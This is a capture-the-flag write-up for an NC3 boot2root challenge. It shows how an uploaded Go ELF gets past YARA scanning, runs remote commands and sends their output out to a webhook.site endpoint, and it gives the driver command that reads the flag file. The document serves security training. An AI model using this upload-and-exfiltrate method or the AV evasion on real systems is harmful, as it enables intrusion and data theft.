# Offensiv julelogistik 1: Eksamen (id 2, Boot2root, 1000)

**Flag:** `NC3{X0r_3lv3s_4r3_th3_b3st_4t_3v4d1ng_AV}`

## The service

One Flight Ops instance serves both this challenge and "Gremlin i nisseklæder"
(`challenge_ids: [2, 3]`), a Flask app on Debian 12 (Werkzeug reports
Python 3.12). The page posts a file to `/submit`:

```
POST /submit   multipart field "binary"
```

`/app/app.py` (readable once you are on the box) shows the whole flow: the upload
must start with `\x7fELF` and be at most 2 MB, it is saved to
`/tmp/submissions/tmpXXXX.elf`, scanned with `yara_x` against ten rules in
`/app/yara_rules` (Elastic Linux backdoor / hacktool / trojan / shellcode sets plus a
local shellcode rule), and if no rule matches it is started through
`/usr/local/bin/run_as_julenisse`, which is `runuser -u julenisse` on the file.
The HTTP reply only ever says `executed` or `blocked` - the program's output is
thrown away.

## Getting output back

Outbound traffic is allowed, so the uploaded ELF carries its own channel. `net/http`
pushes a static Go binary past 2 MB, so `solver/gift` writes the HTTP request by hand
over a `syscall` socket, which keeps it around 1.5 MB:

```
POST /<webhook-uuid> HTTP/1.0
Host: webhook.site
```

`solver/ojl` is the driver: it builds `solver/gift` with the command, the webhook URL and
a per-run marker baked in through `-ldflags -X`, uploads the ELF, then polls the
webhook.site request API for the newest request that starts with that marker.
webhook.site throttles anonymous API reads to roughly one per eight seconds, so the
poll interval is three seconds and a rate-limited HTML page is treated as "not yet".

One upload therefore equals one command:

```
./bin/ojl -url https://offensiv-julelogistik-1-eksamen-<id>-ctf.challs.challenges-nc3ctf.dk/ \
  -hook <uuid> -cmd 'cat /home/julenisse/flag.txt'
```

`bore` and `serveo` both failed to give a public port (bore.pub timed out, serveo
reported public TCP forwarding unavailable), which is why the payload dials out to a
webhook instead of a reverse shell.

## Finding the flag

`id` reports `uid=1001(julenisse)`, and `/home/julenisse` holds the answer:

```
-r--------. 1 julenisse julenisse 42 Nov 25 21:01 flag.txt
```

`cat /home/julenisse/flag.txt` returns the flag. The YARA scan never actually
mattered for the score: any plain Go ELF passes it, and the interesting part was the
output channel.

## Notes for the follow-up

- The container runs `cron -f -P` as root and one Flask worker as `www-data`;
  `/opt` and `/build` are empty.
- `/tmp/submissions` accumulates every clean ELF until the container restarts, so
  old uploads stay on disk and can be re-run by path.
